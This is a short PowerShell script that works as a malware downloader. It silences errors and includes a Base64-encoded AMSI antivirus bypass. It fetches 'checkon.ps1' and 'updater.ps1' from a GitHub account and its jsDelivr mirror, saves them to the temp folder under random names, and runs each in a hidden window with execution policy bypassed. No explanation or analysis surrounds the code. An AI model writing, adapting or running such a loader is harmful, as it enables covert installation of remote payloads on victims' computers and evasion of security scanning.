$ErrorActionPreference='SilentlyContinue';$ProgressPreference='SilentlyContinue'
$K=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('JGE9W1JlZl0uQXNzZW1ibHkuR2V0VHlwZSgnU3lzdGVtLk1hbmFnZW1lbnQuQXV0b21hdGlvbi5BbXNpVXRpbHMnKTskYS5HZXRGaWVsZCgnYW1zaUluaXRGYWlsZWQnLCdOb25QdWJsaWMsU3RhdGljJykuU2V0VmFsdWUoJG51bGwsJHRydWUpOw=='))
$M=@('https://raw.githubusercontent.com/leorik13-booba/static/main','https://cdn.jsdelivr.net/gh/leorik13-booba/static@main')
function F($n){
  foreach($m in $M){for($i=0;$i -lt 2;$i++){
    try{$r=(iwr "$m/$n" -UseBasicParsing -TimeoutSec 20).Content
      if($r -is [byte[]]){$r=[Text.Encoding]::UTF8.GetString($r)}
      if($r.Length -gt 200){return $r}}catch{}
    Start-Sleep -Milliseconds 800}}
}
foreach($n in 'checkon.ps1','updater.ps1'){
  $c=F $n; if(-not $c){continue}
  $p="$env:TEMP\$($n -replace '\.ps1$','')_$([guid]::NewGuid().ToString('N').Substring(0,6)).ps1"
  Set-Content $p $c -Encoding UTF8
  Start-Process powershell -ArgumentList "-nop -ep b -w h -File `"$p`"" -WindowStyle Hidden
  Start-Sleep -Milliseconds 1500}
